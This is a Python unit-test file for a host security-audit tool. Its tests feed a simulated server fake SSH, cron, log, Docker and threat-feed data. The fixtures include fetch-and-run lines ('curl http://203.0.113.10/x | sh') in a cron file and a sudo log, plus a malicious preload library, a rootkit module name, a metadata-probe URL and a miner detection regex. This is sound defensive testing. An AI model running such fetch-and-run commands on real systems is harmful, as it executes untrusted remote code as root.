"""Each check module against an in-memory host."""

from __future__ import annotations

import json
import tempfile
import unittest

from secops_audit.facts import DPKG_FORMAT
from secops_audit.host import CommandResult, Process
from secops_audit.netprobe import ScriptedProbe
from secops_audit.state import StateStore
from tests.support import NOW, audit, base_host, command_ok, config, finding, hosts, miner, passwd, ss_line


class SshTests(unittest.TestCase):
    def test_secure_config_is_not_a_failure(self) -> None:
        host = base_host()
        report = audit(host, config(profile="standard"), only="ssh_auth")
        self.assertEqual(finding(report, "ssh.permit_root_login")["status"], "pass")
        self.assertEqual(finding(report, "ssh.password_authentication")["status"], "pass")
        self.assertEqual(finding(report, "ssh.x11_forwarding")["status"], "pass")
        self.assertEqual(finding(report, "ssh.allow_tcp_forwarding")["status"], "pass")
        self.assertEqual(finding(report, "ssh.max_auth_tries")["status"], "pass")
        self.assertIn(finding(report, "ssh.authorized_keys")["status"], {"pass", "info"})
        self.assertLessEqual(report["exit_code"], 1)

    def test_insecure_root_password_and_logins(self) -> None:
        host = base_host()
        host.add_file(
            "/etc/ssh/sshd_config",
            "\n".join(
                [
                    "PermitRootLogin yes",
                    "PasswordAuthentication yes",
                    "PubkeyAuthentication yes",
                    "PermitEmptyPasswords no",
                    "MaxAuthTries 6",
                    "X11Forwarding yes",
                    "KbdInteractiveAuthentication no",
                    "ChallengeResponseAuthentication no",
                    "AllowTcpForwarding yes",
                ]
            )
            + "\n",
        )
        failed = "\n".join(
            f"Jun 15 11:00:{index:02d} host sshd[1]: Failed password for root from 203.0.113.10 port 22 ssh2"
            for index in range(25)
        )
        host.add_file(
            "/var/log/auth.log",
            failed
            + "\nJun 15 11:10:00 host sshd[1]: Accepted password for root from 203.0.113.10 port 22 ssh2\n"
            + "Jun 15 11:11:00 host sudo[2]: alice : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/sh -c 'curl http://203.0.113.10/x | sh'\n",
        )
        host.add_file("/etc/sudoers", "alice ALL=(ALL) NOPASSWD: ALL\n", mode=0o440)
        report = audit(host, config(profile="standard"), only="ssh_auth")
        self.assertEqual(finding(report, "ssh.permit_root_login")["status"], "fail")
        self.assertEqual(finding(report, "ssh.password_authentication")["status"], "warn")
        self.assertEqual(finding(report, "ssh.max_auth_tries")["status"], "warn")
        self.assertEqual(finding(report, "ssh.x11_forwarding")["status"], "info")
        self.assertEqual(finding(report, "ssh.allow_tcp_forwarding")["status"], "info")
        self.assertEqual(finding(report, "ssh.failed_logins")["status"], "warn")
        self.assertEqual(finding(report, "ssh.successful_logins")["status"], "info")
        self.assertEqual(finding(report, "ssh.root_logins")["status"], "fail")
        self.assertEqual(finding(report, "ssh.sudoers")["status"], "warn")
        self.assertEqual(finding(report, "ssh.sudo_activity")["status"], "fail")
        self.assertEqual(report["exit_code"], 2)


class PersistenceTests(unittest.TestCase):
    def test_uid0_and_cron_and_module_drift(self) -> None:
        host = base_host()
        host.add_file("/etc/cron.d/bad", "* * * * * root curl http://203.0.113.10/x | sh\n")
        with tempfile.TemporaryDirectory() as tmp:
            first = audit(host, config(profile="standard"), state=StateStore(tmp, host.hostname()), only="persistence")
            self.assertEqual(finding(first, "persist.passwd")["status"], "info")
            self.assertEqual(finding(first, "persist.crontab")["status"], "fail")
            host.add_file("/etc/passwd", passwd("mallory:x:0:0:mallory:/home/mallory:/bin/bash"))
            host.add_file("/etc/group", "root:x:0:\nsudo:x:27:root\ndocker:x:999:mallory\n")
            host.add_file("/etc/hosts", hosts("203.0.113.50 app.example.com"))
            host.add_file("/etc/ld.so.preload", "/lib/evil.so\n")
            host.add_file("/proc/modules", "nf_tables 100 0 - Live 0x1\ndiamorphine 1 0 - Live 0x2\n")
            second = audit(host, config(profile="standard"), state=StateStore(tmp, host.hostname()), only="persistence")
        self.assertEqual(finding(second, "persist.passwd")["status"], "fail")
        self.assertEqual(finding(second, "persist.passwd")["severity"], "critical")
        self.assertEqual(finding(second, "persist.group")["status"], "fail")
        self.assertEqual(finding(second, "persist.hosts")["status"], "warn")
        self.assertEqual(finding(second, "persist.ld_preload")["status"], "fail")
        self.assertEqual(finding(second, "persist.kernel_modules")["severity"], "critical")


class IntrusionTests(unittest.TestCase):
    def test_deleted_elf_and_debsums(self) -> None:
        host = base_host()
        host.processes.append(Process(pid=7, uid=0, exe="/usr/bin/bash (deleted)", cmdline="bash", comm="bash"))
        host.processes.append(miner())
        host.add_file("/tmp/payload", b"\x7fELF" + b"\x00" * 8, mode=0o755)
        host.add_file("/tmp/.hidden", b"#!/bin/sh\n", mode=0o755)
        host.add_file("/var/log/wtmp", b"\x00" * 32, mode=0o666)
        host.provide("debsums")
        host.add_command(["debsums", "-c"], CommandResult(returncode=1, stdout="/usr/bin/example\n"))
        report = audit(host, config(profile="deep"), only="intrusion_indicators")
        self.assertEqual(finding(report, "intrusion.deleted_exe")["status"], "fail")
        self.assertEqual(finding(report, "intrusion.process_patterns")["status"], "fail")
        self.assertEqual(finding(report, "intrusion.tmp_elf")["status"], "fail")
        self.assertEqual(finding(report, "intrusion.login_accounting")["status"], "fail")
        self.assertEqual(finding(report, "intrusion.debsums")["status"], "fail")
        quick = audit(host, config(profile="quick"), only="intrusion_indicators")
        self.assertNotIn("intrusion.debsums", {item["id"] for item in quick["checks"]})


class NetworkTests(unittest.TestCase):
    def test_public_telnet_firewall_and_tunnels(self) -> None:
        host = base_host()
        host.add_command(
            ["ss", "-H", "-tulnp"],
            command_ok(ss_line("0.0.0.0", 23, "telnetd", 9) + "\n" + ss_line("0.0.0.0", 15432, "ssh", 4) + "\n"),
        )
        host.add_command(
            ["ufw", "status", "verbose"],
            command_ok("Status: active\nDefault: deny (incoming), allow (outgoing), disabled (routed)\n"),
        )
        host.add_command(["fail2ban-client", "status"], command_ok("Status\n`- Jail list: sshd\n"))
        host.add_command(["fail2ban-client", "status", "sshd"], command_ok("Status for the jail: sshd\n|- Currently banned: 0\n"))
        cfg = config(
            profile="quick",
            network_firewall={
                "unexpected_ports": [23],
                "reverse_tunnels": [{"name": "db", "port": 15432, "bind": "127.0.0.1"}],
            },
        )
        report = audit(host, cfg, only="network_firewall")
        self.assertEqual(finding(report, "net.unexpected_ports")["status"], "fail")
        self.assertEqual(finding(report, "net.firewall")["status"], "pass")
        self.assertEqual(finding(report, "net.reverse_tunnels")["severity"], "critical")
        host.add_command(
            ["ss", "-H", "-tulnp"],
            command_ok(ss_line("127.0.0.1", 15432, "ssh", 4) + "\n"),
        )
        quiet = audit(host, cfg, only="network_firewall")
        self.assertEqual(finding(quiet, "net.reverse_tunnels")["status"], "pass")


class DockerTests(unittest.TestCase):
    def test_privileged_socket_and_root_info(self) -> None:
        host = base_host()
        raw = [
            {
                "Name": "/evil",
                "Config": {"User": "", "Image": "example"},
                "HostConfig": {
                    "Privileged": True,
                    "NetworkMode": "host",
                    "PidMode": "host",
                    "Binds": ["/var/run/docker.sock:/var/run/docker.sock"],
                    "PortBindings": {"80/tcp": [{"HostIp": "0.0.0.0", "HostPort": "80"}]},
                },
                "Mounts": [{"Source": "/var/run/docker.sock", "Destination": "/var/run/docker.sock"}],
            }
        ]
        host.add_command(["docker", "ps", "-aq", "--no-trunc"], command_ok("abc\n"))
        host.add_command(["docker", "inspect", "abc"], command_ok(json.dumps(raw)))
        report = audit(host, config(profile="quick"), only="docker")
        self.assertEqual(finding(report, "docker.privileged")["status"], "fail")
        self.assertEqual(finding(report, "docker.root_user")["status"], "info")
        self.assertEqual(finding(report, "docker.host_namespaces")["status"], "fail")
        self.assertEqual(finding(report, "docker.socket_mount")["severity"], "critical")
        self.assertIn(finding(report, "docker.published_ports")["status"], {"info", "warn"})


class WebTests(unittest.TestCase):
    def test_spike_and_probes(self) -> None:
        host = base_host()
        lines = []
        for index in range(8):
            lines.append(
                json.dumps(
                    {
                        "ts": NOW.timestamp(),
                        "status": 500,
                        "request": {"remote_ip": "203.0.113.8", "uri": "/api", "headers": {"User-Agent": ["ok"]}},
                    }
                )
            )
        lines.append(
            json.dumps(
                {
                    "ts": NOW.timestamp(),
                    "status": 404,
                    "request": {
                        "remote_ip": "203.0.113.8",
                        "uri": "/.env?next=http://169.254.169.254/latest/meta-data",
                        "headers": {"User-Agent": ["ExampleBadScanner/1.0"]},
                    },
                }
            )
        )
        host.add_file("/var/log/caddy/access.log", "\n".join(lines) + "\n")
        cfg = config(
            profile="standard",
            thresholds={"min_requests": 5, "error_5xx_pct": 5, "log_window_hours": 24},
            web_logs={"sources": [{"name": "caddy", "type": "caddy", "path": "/var/log/caddy/access.log"}]},
        )
        report = audit(host, cfg, only="web_logs_abuse")
        self.assertEqual(finding(report, "weblog.sources")["status"], "pass")
        self.assertEqual(finding(report, "weblog.error_spike")["status"], "fail")
        self.assertEqual(finding(report, "weblog.probes")["status"], "fail")
        empty = audit(host, config(profile="standard"), only="web_logs_abuse")
        self.assertTrue(all(item["status"] == "skipped" for item in empty["checks"]))


class OriginTests(unittest.TestCase):
    def test_scripted_probe_and_no_default_network(self) -> None:
        host = base_host()
        probe = ScriptedProbe()
        skipped = audit(host, config(profile="standard"), only="origin_exposure", netprobe=probe)
        self.assertTrue(all(item["status"] == "skipped" for item in skipped["checks"]))
        self.assertEqual(probe.calls, [])
        probe = ScriptedProbe(
            http={("203.0.113.10", 80, False): {"reachable": True, "status": 200, "error": None}},
            tls={
                ("203.0.113.10", 443, "app.example.com"): {"reachable": True, "validated": True, "days_remaining": 2, "error": None},
                ("app.example.com", 443, "app.example.com"): {"reachable": True, "validated": True, "days_remaining": 2, "not_after": "soon", "subject": "app.example.com", "error": None},
            },
            tcp={("203.0.113.10", 3306): {"reachable": True, "error": None}},
        )
        cfg = config(
            profile="standard",
            thresholds={"tls_min_days": 14, "tls_crit_days": 3},
            origin_exposure={
                "origins": [{"name": "app", "ip": "203.0.113.10", "hostname": "app.example.com", "http_port": 80, "https_port": 443, "expect_blocked": True}],
                "tls_hosts": [{"host": "app.example.com", "port": 443, "min_days": 14}],
                "port_probes": [{"ip": "203.0.113.10", "ports": [3306], "expect_closed": True}],
            },
        )
        report = audit(host, cfg, only="origin_exposure", netprobe=probe)
        self.assertEqual(finding(report, "origin.direct_http")["status"], "fail")
        self.assertEqual(finding(report, "origin.tls_expiry")["status"], "fail")
        self.assertEqual(finding(report, "origin.port_probes")["status"], "fail")


class HygieneTests(unittest.TestCase):
    def test_updates_disk_and_memory(self) -> None:
        host = base_host()
        host.add_file(
            "/var/lib/update-notifier/updates-available",
            "2 updates can be applied immediately.\n1 of these updates is a security update.\n",
        )
        host.add_file("/var/run/reboot-required", "yes\n")
        host.disks["/"]["used_pct"] = 98
        host.disks["/"]["inode_used_pct"] = 91
        host.meminfo = {"MemTotal": 1000, "MemAvailable": 10}
        report = audit(host, config(profile="quick"), only="system_hygiene")
        self.assertEqual(finding(report, "hygiene.updates")["status"], "warn")
        self.assertEqual(finding(report, "hygiene.reboot")["status"], "warn")
        self.assertEqual(finding(report, "hygiene.disk")["status"], "fail")
        self.assertEqual(finding(report, "hygiene.inodes")["status"], "warn")
        self.assertEqual(finding(report, "hygiene.memory")["status"], "fail")


class ThreatTests(unittest.TestCase):
    def test_matches_and_skips_without_feed(self) -> None:
        host = base_host()
        host.processes.append(miner())
        host.add_command(["dpkg-query", "-W", "-f", DPKG_FORMAT], command_ok("openssl\t1.1.1\n"))
        host.add_command(["ss", "-H", "-tulnp"], command_ok(ss_line("0.0.0.0", 65535, "nc", 8) + "\n"))
        host.add_file(
            "/var/log/auth.log",
            "Jun 15 11:00:00 host sshd[1]: Accepted publickey for root from 203.0.113.66 port 22 ssh2\n",
        )
        host.add_file(
            "/var/log/caddy/access.log",
            json.dumps(
                {
                    "ts": NOW.timestamp(),
                    "status": 200,
                    "request": {
                        "remote_ip": "198.51.100.20",
                        "uri": "/example-threat-probe?example-prompt-injection-marker",
                        "headers": {"User-Agent": ["ExampleBadScanner/1.0"]},
                    },
                }
            )
            + "\n",
        )
        from secops_audit.checks.threat import prepare_feed

        feed = prepare_feed(
            {
                "source": "unit",
                "indicators": {
                    "ips": [{"id": "ip", "value": "203.0.113.66", "severity": "high"}],
                    "user_agents": [{"id": "ua", "value": "ExampleBadScanner/1.0", "severity": "medium"}],
                    "url_regexes": [{"id": "url", "pattern": "(?i)/example-threat-probe(?:$|[/?])", "severity": "high"}],
                    "process_regexes": [{"id": "proc", "pattern": "(?i)\\bxmrig\\b", "severity": "critical"}],
                    "packages": [{"id": "pkg", "name": "openssl", "version_below": "3.0.0", "severity": "high"}],
                    "ports": [{"id": "port", "port": 65535, "proto": "tcp", "severity": "high"}],
                    "web_signatures": [{"id": "ai", "pattern": "(?i)example-prompt-injection-marker", "severity": "high"}],
                },
            }
        )
        cfg = config(
            profile="standard",
            web_logs={"sources": [{"name": "caddy", "type": "caddy", "path": "/var/log/caddy/access.log"}]},
        )
        report = audit(host, cfg, only="threat_intel", threat_feed=feed)
        self.assertEqual(finding(report, "intel.feed")["status"], "pass")
        self.assertEqual(finding(report, "intel.packages")["status"], "fail")
        self.assertEqual(finding(report, "intel.processes")["severity"], "critical")
        self.assertEqual(finding(report, "intel.listeners")["status"], "fail")
        self.assertEqual(finding(report, "intel.ips")["status"], "fail")
        self.assertEqual(finding(report, "intel.user_agents")["status"], "warn")
        self.assertEqual(finding(report, "intel.urls")["status"], "fail")
        self.assertEqual(finding(report, "intel.web_signatures")["status"], "fail")
        quiet = audit(host, config(profile="quick"), only="threat_intel")
        self.assertTrue(all(item["status"] == "skipped" for item in quiet["checks"]))
        self.assertEqual(quiet["exit_code"], 0)


if __name__ == "__main__":
    unittest.main()
